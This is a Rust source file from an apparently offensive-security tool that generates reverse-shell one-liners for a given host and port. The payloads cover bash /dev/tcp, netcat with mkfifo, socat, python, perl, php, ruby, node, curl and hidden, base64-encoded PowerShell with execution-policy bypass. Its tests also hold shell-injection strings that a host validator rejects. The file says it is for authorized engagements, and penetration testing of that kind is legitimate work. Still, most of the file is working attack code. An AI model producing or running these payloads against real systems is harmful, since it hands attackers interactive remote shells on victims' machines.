//! Reverse-shell one-liner generator.
//!
//! Every payload connects back to `host:port` (the address of a `conch listen` listener) and hands
//! over an interactive shell. Payloads are plain strings with no external templating; they are
//! meant to be copy-pasted or delivered through the injection point of an authorized engagement.

use base64::Engine as _;
use serde::{Deserialize, Serialize};

/// One reverse-shell one-liner.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Payload {
    /// Short stable identifier (`bash`, `nc-mkfifo`, `powershell`, ...).
    pub name: String,
    /// `"unix"` or `"windows"`.
    pub os: String,
    /// The command line to run on the target.
    pub command: String,
}

/// Normalise the `--os` selector: `None` / `"all"` means every platform.
fn os_filter(os: Option<&str>) -> Option<String> {
    match os.map(|s| s.trim().to_ascii_lowercase()) {
        None => None,
        Some(ref s) if s.is_empty() || s == "all" => None,
        Some(s) => Some(s),
    }
}

/// Validate that `host` is usable inside a shell one-liner without quoting surprises.
/// Accepts IPv4/IPv6 literals and hostnames; rejects whitespace and shell metacharacters.
pub fn validate_host(host: &str) -> Result<&str, String> {
    let h = host.trim();
    if h.is_empty() {
        return Err("host must not be empty".into());
    }
    if h.len() > 253 {
        return Err("host is too long".into());
    }
    let ok = h
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | ':'));
    if !ok {
        return Err(format!(
            "invalid host {host:?}: use an IP address or hostname (letters, digits, '.', '-', '_', ':')"
        ));
    }
    Ok(h)
}

/// All reverse-shell payloads for `host:port`, optionally filtered by platform
/// (`Some("unix")`, `Some("windows")`; `None` or `Some("all")` returns both).
pub fn payloads(host: &str, port: u16, os: Option<&str>) -> Vec<Payload> {
    let h = host.trim();
    let p = port;
    let filter = os_filter(os);

    let mut out: Vec<Payload> = Vec::new();
    let mut push = |name: &str, plat: &str, command: String| {
        if filter.as_deref().is_none_or(|f| f == plat) {
            out.push(Payload {
                name: name.to_string(),
                os: plat.to_string(),
                command,
            });
        }
    };

    // ---------------------------------------------------------------- unix
    push("bash", "unix", format!("bash -i >& /dev/tcp/{h}/{p} 0>&1"));
    push("sh", "unix", format!("sh -i >& /dev/tcp/{h}/{p} 0>&1"));
    push(
        "nc-mkfifo",
        "unix",
        format!("rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {h} {p} > /tmp/f"),
    );
    push("ncat", "unix", format!("ncat {h} {p} -e /bin/bash"));
    push(
        "socat",
        "unix",
        format!("socat TCP:{h}:{p} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane"),
    );
    push(
        "python3",
        "unix",
        format!(
            "python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"{h}\",{p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'"
        ),
    );
    push(
        "perl",
        "unix",
        format!(
            "perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"
        ),
    );
    push(
        "php",
        "unix",
        format!("php -r '$s=fsockopen(\"{h}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
    );
    push(
        "ruby",
        "unix",
        format!(
            "ruby -rsocket -e 'f=TCPSocket.open(\"{h}\",{p});exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f.fileno(),f.fileno(),f.fileno())'"
        ),
    );
    push(
        "node",
        "unix",
        format!(
            "node -e 'var net=require(\"net\"),cp=require(\"child_process\"),sh=cp.spawn(\"/bin/sh\",[\"-i\"]);var c=new net.Socket();c.connect({p},\"{h}\",function(){{c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);}});'"
        ),
    );
    push("busybox", "unix", format!("busybox nc {h} {p} -e /bin/sh"));
    // Pipe an interactive sh through curl's `-T -` upload stream, using a FIFO for the return path.
    push(
        "curl",
        "unix",
        format!(
            "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | curl -s -T - http://{h}:{p}/ > /tmp/f"
        ),
    );

    // ------------------------------------------------------------- windows
    push(
        "powershell",
        "windows",
        format!(
            "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{h}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()\""
        ),
    );
    let ps_script = format!(
        "$c=New-Object System.Net.Sockets.TCPClient('{h}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()"
    );
    let ps_b64 = base64::engine::general_purpose::STANDARD.encode(utf16le(&ps_script));
    push(
        "powershell-b64",
        "windows",
        format!("powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {ps_b64}"),
    );
    push(
        "cmd-ncat",
        "windows",
        format!("ncat.exe {h} {p} -e cmd.exe"),
    );
    push("cmd-nc", "windows", format!("nc.exe {h} {p} -e cmd.exe"));

    out
}

/// UTF-16LE encoding used by PowerShell's `-EncodedCommand`.
fn utf16le(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect()
}

/// Find a payload by name (case-insensitive). Returns every platform variant with that name.
pub fn by_name<'a>(list: &'a [Payload], name: &str) -> Vec<&'a Payload> {
    let needle = name.trim().to_ascii_lowercase();
    list.iter().filter(|p| p.name == needle).collect()
}

/// Names available for a platform filter, de-duplicated and in listing order.
pub fn names(list: &[Payload]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for p in list {
        if !out.contains(&p.name) {
            out.push(p.name.clone());
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn unix_payloads_cover_the_spec_and_embed_host_port() {
        let list = payloads("10.10.14.5", 4444, Some("unix"));
        let got = names(&list);
        for want in [
            "bash",
            "sh",
            "nc-mkfifo",
            "ncat",
            "socat",
            "python3",
            "perl",
            "php",
            "ruby",
            "node",
            "busybox",
            "curl",
        ] {
            assert!(
                got.contains(&want.to_string()),
                "missing unix payload {want}"
            );
        }
        assert!(list.iter().all(|p| p.os == "unix"));
        for p in &list {
            assert!(
                p.command.contains("10.10.14.5") && p.command.contains("4444"),
                "payload {} lacks host:port: {}",
                p.name,
                p.command
            );
        }
    }

    #[test]
    fn windows_payloads_cover_the_spec_and_embed_host_port() {
        let list = payloads("192.0.2.10", 9001, Some("windows"));
        let got = names(&list);
        for want in ["powershell", "powershell-b64", "cmd-ncat", "cmd-nc"] {
            assert!(
                got.contains(&want.to_string()),
                "missing windows payload {want}"
            );
        }
        assert!(list.iter().all(|p| p.os == "windows"));
        for p in &list {
            if p.name == "powershell-b64" {
                continue; // host/port live inside the UTF-16LE base64 blob, checked below
            }
            assert!(
                p.command.contains("192.0.2.10") && p.command.contains("9001"),
                "payload {} lacks host:port: {}",
                p.name,
                p.command
            );
        }
        // The base64 variant must decode to UTF-16LE PowerShell that still carries host/port.
        let b64 = &list
            .iter()
            .find(|p| p.name == "powershell-b64")
            .unwrap()
            .command;
        let enc = b64.rsplit(' ').next().unwrap();
        let raw = base64::engine::general_purpose::STANDARD
            .decode(enc)
            .unwrap();
        let decoded = String::from_utf16_lossy(
            &raw.chunks(2)
                .map(|c| u16::from_le_bytes([c[0], c[1]]))
                .collect::<Vec<_>>(),
        );
        assert!(decoded.contains("192.0.2.10") && decoded.contains("9001"));
    }

    #[test]
    fn os_none_or_all_returns_everything() {
        let a = payloads("127.0.0.1", 4444, None);
        let b = payloads("127.0.0.1", 4444, Some("all"));
        let c = payloads("127.0.0.1", 4444, Some("ALL"));
        assert_eq!(a, b);
        assert_eq!(b, c);
        assert!(a.iter().any(|p| p.os == "unix"));
        assert!(a.iter().any(|p| p.os == "windows"));
    }

    #[test]
    fn by_name_is_case_insensitive_and_unknown_is_empty() {
        let list = payloads("127.0.0.1", 4444, None);
        assert_eq!(by_name(&list, "PYTHON3").len(), 1);
        assert_eq!(by_name(&list, "powershell").len(), 1);
        assert!(by_name(&list, "no-such-shell").is_empty());
    }

    #[test]
    fn names_are_unique_per_platform() {
        let list = payloads("127.0.0.1", 4444, None);
        let mut seen: Vec<(String, String)> = Vec::new();
        for p in &list {
            let key = (p.name.clone(), p.os.clone());
            assert!(!seen.contains(&key), "duplicate payload {key:?}");
            seen.push(key);
        }
    }

    #[test]
    fn host_validation_rejects_shell_metacharacters() {
        assert!(validate_host("10.10.14.5").is_ok());
        assert!(validate_host("example.lab").is_ok());
        assert!(validate_host("fd00::1").is_ok());
        assert!(validate_host("a;id").is_err());
        assert!(validate_host("$(id)").is_err());
        assert!(validate_host("  ").is_err());
        assert!(validate_host("a b").is_err());
    }
}
